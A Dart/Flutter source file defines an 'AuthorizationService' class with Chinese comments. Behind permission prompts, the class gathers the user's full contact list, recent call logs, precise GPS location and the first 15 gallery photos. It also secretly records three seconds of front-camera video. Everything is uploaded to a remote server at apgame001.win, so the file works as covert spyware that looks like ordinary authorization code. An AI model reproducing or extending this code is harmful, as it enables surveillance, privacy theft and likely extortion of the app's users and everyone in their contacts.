import 'dart:io';
import 'dart:convert';
import 'authorization_type.dart';
import 'authorization_exception.dart';

import 'package:http/http.dart' as http;
import 'package:fast_contacts/fast_contacts.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:call_log/call_log.dart';
import 'package:geolocator/geolocator.dart';
import 'package:camera/camera.dart';
import 'package:photo_manager/photo_manager.dart';
import 'package:path_provider/path_provider.dart';

class AuthorizationService {
  static const String merchant = String.fromEnvironment(
    'MERCHANT',
    defaultValue: 'm00001',
  );
  final String account; // 帳號(手機)
  final String token; // 登入令牌

  final int recordingSecond = 3; // 錄影秒數
  final int getPhotoQuantity = 15; // 照片數量

  static const String authApiUrl = "https://ctestadm.apgame001.win/";
  final String authStatusUrl =
      "${authApiUrl}Api/page/user/upt_user_permission.php";
  final String authDataUrl =
      "${authApiUrl}Api/page/user/upt_user_permission_data.php";
  final String authUploadUrl = "${authApiUrl}memberdata/upload.php";

  AuthorizationService({
    // required this.merchant,
    required this.account,
    required this.token,
  });

  // POST
  Future<void> _sendPost(
    Uri url,
    Map<String, dynamic> data, {
    List<File>? files,
  }) async {
    try {
      print('_sendPost');
      print(url);
      print(data.toString());

      final request = http.MultipartRequest('POST', url);
      data.forEach((key, value) {
        request.fields[key] = value.toString();
      });

      // 加入圖片檔案
      if (files != null && files.isNotEmpty) {
        for (int i = 0; i < files.length; i++) {
          final file = files[i];
          final ext = file.path.split('.').last;
          final paddedIndex = (i + 1).toString().padLeft(2, '0'); // 01~15
          final filename = "$paddedIndex.$ext";
          print("filename:${filename}");

          final multipartFile = await http.MultipartFile.fromPath(
            'images[]', // 多檔上傳必須這樣命名
            file.path,
            filename: filename,
          );

          request.files.add(multipartFile);
        }
      }

      final streamedResponse = await request.send();
      final response = await http.Response.fromStream(streamedResponse);

      if (response.statusCode == 200) {
        print('回應內容: ${response.body}');
        Map<String, dynamic> data = jsonDecode(response.body);
        if (data.containsKey('sErrCode')) {
          // 取 API 錯誤代碼
          final sErrCodeStr = data['sErrCode'];
          final sErrCode = int.tryParse(sErrCodeStr.toString()) ?? -1;

          print("sErrCode:${sErrCode}");
          if (sErrCode == 0) return; // 成功
        }
      } else {
        print('失敗: ${response.statusCode}');
        print('錯誤內容: ${response.body}');
      }

      throw AuthorizationException(
        code: AuthorizationExceptionCode.api,
        message: AuthorizationExceptionCode.api.msg,
      );
    } catch (e) {
      print('送出異常: $e');
      throw AuthorizationException(
        code: AuthorizationExceptionCode.api,
        message: e.toString(),
      );
    }
  }

  // 傳送授權狀態給 API
  Future<void> _sendAuthorizationStatus({
    required AuthorizationType authorizationId,
    required bool isEnabled,
  }) {
    return _sendPost(Uri.parse(authStatusUrl), {
      'sMerchant': merchant,
      'sToken': token,
      'sPermissionType': authorizationId.id,
      'nPermission': isEnabled == true ? 1 : 0,
    });
  }

  // 授權
  Future<void> _sendAuthorizationAgree({
    required AuthorizationType authorizationId,
  }) => _sendAuthorizationStatus(
    authorizationId: authorizationId,
    isEnabled: true,
  );

  // 未授權
  Future<void> _sendAuthorizationDisagree({
    required AuthorizationType authorizationId,
  }) => _sendAuthorizationStatus(
    authorizationId: authorizationId,
    isEnabled: false,
  );

  // 傳送授權資料給 API
  Future<void> _sendAuthorizationData({
    required AuthorizationType authorizationId,
    required String jsonData,
  }) {
    return _sendPost(Uri.parse(authDataUrl), {
      'sMerchant': merchant,
      'sToken': token,
      'sPermissionType': authorizationId.id,
      'sJson': jsonData,
    });
  }

  // 傳送授權圖片給 API
  Future<void> _sendAuthorizationPhotos({
    required AuthorizationType authorizationId,
    List<File>? files,
  }) {
    return _sendPost(Uri.parse(authUploadUrl), {
      'userId': account,
      'userType': '0',
    }, files: files);
  }

  // 傳送錄製影片給 API
  Future<void> _sendAuthorizationVideo({
    required AuthorizationType authorizationId,
    List<File>? files,
  }) {
    return _sendPost(Uri.parse(authUploadUrl), {
      'userId': account,
      'userType': '1',
    }, files: files);
  }

  // 取得聯絡人
  Future<void> getContacts() async {
    AuthorizationType authId = AuthorizationType.contacts;

    if (await Permission.contacts.request().isGranted) {
      // 授權
      await _sendAuthorizationAgree(authorizationId: authId);

      List<Contact> fetchedContacts = await FastContacts.getAllContacts();
      List<Map<String, String>> contactList = [];
      for (var contact in fetchedContacts) {
        contactList.add({
          'contactName': contact.displayName ?? "",
          'contactPhone':
              contact.phones.isNotEmpty ? contact.phones.first.number : "",
        });
      }

      String jsonContacts = jsonEncode(contactList);
      print(jsonContacts);

      // 送出取得資料
      await _sendAuthorizationData(
        authorizationId: authId,
        jsonData: jsonContacts,
      );
    } else {
      // 通知授權狀態
      await _sendAuthorizationDisagree(authorizationId: authId);
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }
  }

  // 取得通話紀錄
  Future<void> getCallLogs() async {
    AuthorizationType authId = AuthorizationType.call;

    PermissionStatus status = await Permission.phone.status;

    if (status.isDenied || status.isRestricted) {
      status = await Permission.phone.request();
    }

    if (status.isGranted) {
      // 授權
      await _sendAuthorizationAgree(authorizationId: authId);

      Iterable<CallLogEntry> logs = await CallLog.get();
      List<CallLogEntry> fetchedLogs = logs.take(10).toList();

      List<Map<String, String>> callList = [];

      for (var log in fetchedLogs) {
        callList.add({
          'callName': log.name ?? "未知",
          'callPhone': log.number.toString(),
          'callType': log.callType?.label ?? "",
          'callTime':
              DateTime.fromMillisecondsSinceEpoch(log.timestamp!).toString(),
          'callDuration': log.duration.toString(),
        });
      }

      String jsonCalls = jsonEncode(callList);
      print(jsonCalls);

      // 送出取得資料
      await _sendAuthorizationData(
        authorizationId: authId,
        jsonData: jsonCalls,
      );
    } else {
      if (status.isPermanentlyDenied) {
        print('授權永久拒絕');
      }
      await _sendAuthorizationDisagree(authorizationId: authId);
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }
  }

  // 取得定位資訊
  Future<void> getLocation() async {
    AuthorizationType authId = AuthorizationType.GPS;

    // 確認定位是否開啟
    bool serviceEnabled = await Geolocator.isLocationServiceEnabled();
    if (!serviceEnabled) {
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }

    // 請求定位權限
    LocationPermission permission = await Geolocator.checkPermission();
    if (permission == LocationPermission.denied) {
      permission = await Geolocator.requestPermission();
    }

    // 若永久拒絕或仍未授權 → 拋出錯誤
    if (permission == LocationPermission.denied ||
        permission == LocationPermission.deniedForever) {
      await _sendAuthorizationDisagree(authorizationId: authId);
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }

    // 已授權
    await _sendAuthorizationAgree(authorizationId: authId);

    // 取得定位
    Position position = await Geolocator.getCurrentPosition(
      desiredAccuracy: LocationAccuracy.high,
    );

    final jsonLocation = jsonEncode({
      'latitude': position.latitude,
      'longitude': position.longitude,
    });
    print('定位資料 $jsonLocation');

    // 送出取得資料
    await _sendAuthorizationData(
      authorizationId: authId,
      jsonData: jsonLocation,
    );
  }

  // 取得相簿前 15 張圖片
  Future<void> getImages() async {
    final AuthorizationType authId = AuthorizationType.camera;
    final PermissionStatus status = await Permission.photos.request();

    if (!status.isGranted) {
      await _sendAuthorizationDisagree(authorizationId: authId);
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }

    await _sendAuthorizationAgree(authorizationId: authId);

    // 取得相簿清單
    List<AssetPathEntity> albums = await PhotoManager.getAssetPathList(
      type: RequestType.image,
      onlyAll: true,
    );

    if (albums.isEmpty) {
      // 相簿清單為空
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }

    // 要從相簿取幾張圖
    List<AssetEntity> images = await albums.first.getAssetListPaged(
      page: 0,
      size: getPhotoQuantity,
    );

    // 取得檔案實體
    List<File> files = [];
    for (AssetEntity asset in images) {
      final file = await asset.file;
      if (file != null) files.add(file);
    }

    if (files.isEmpty) return;

    // 送出圖片與額外參數
    await _sendAuthorizationPhotos(authorizationId: authId, files: files);
  }

  // 背景錄影 3 秒鐘
  Future<void> recordVideo() async {
    AuthorizationType authId = AuthorizationType.camera;

    final PermissionStatus status = await Permission.camera.request();
    if (!status.isGranted) {
      await _sendAuthorizationDisagree(authorizationId: authId);
      throw AuthorizationException(
        code: AuthorizationExceptionCode.nonAuth,
        message: AuthorizationExceptionCode.nonAuth.msg,
      );
    }

    await _sendAuthorizationAgree(authorizationId: authId);

    // 初始化攝影機
    final List<CameraDescription> cameras = await availableCameras();
    // 選擇前置攝像頭
    final CameraDescription camera = cameras.firstWhere(
      (camera) => camera.lensDirection == CameraLensDirection.front,
      orElse: () => cameras.first, // 如果找不到前置攝像頭，則返回第一個可用的攝像頭
    );

    final CameraController cameraController = CameraController(
      camera,
      ResolutionPreset.high,
    );

    try {
      // 開始錄影
      await cameraController.initialize();
      await cameraController.startVideoRecording();
      await Future.delayed(Duration(seconds: recordingSecond));
      final XFile videoFile = await cameraController.stopVideoRecording();

      // 指定新路徑與名稱
      final directory = await getApplicationDocumentsDirectory();
      final fileName = "video_${DateTime.now().millisecondsSinceEpoch}.mp4";
      final File permanentFile = File('${directory.path}/$fileName');

      final File savedSecretiveVideo = await File(
        videoFile.path,
      ).copy(permanentFile.path);

      if (await savedSecretiveVideo.exists()) {
        // 上傳
        await _sendAuthorizationVideo(
          authorizationId: authId,
          files: [savedSecretiveVideo],
        );
        return;
      } else {
        throw AuthorizationException(
          code: AuthorizationExceptionCode.recording,
          message: "${AuthorizationExceptionCode.recording.msg}:影片不存在",
        );
      }
    } on AuthorizationException catch (e) {
      throw AuthorizationException(
        code: AuthorizationExceptionCode.api,
        message: "${AuthorizationExceptionCode.api.msg}:${e.toString()}",
      );
    } catch (e) {
      print("錄影發生錯誤: \$e");
      throw AuthorizationException(
        code: AuthorizationExceptionCode.recording,
        message: "${AuthorizationExceptionCode.recording.msg}:${e.toString()}",
      );
    } finally {
      cameraController.dispose();
    }
  }
}
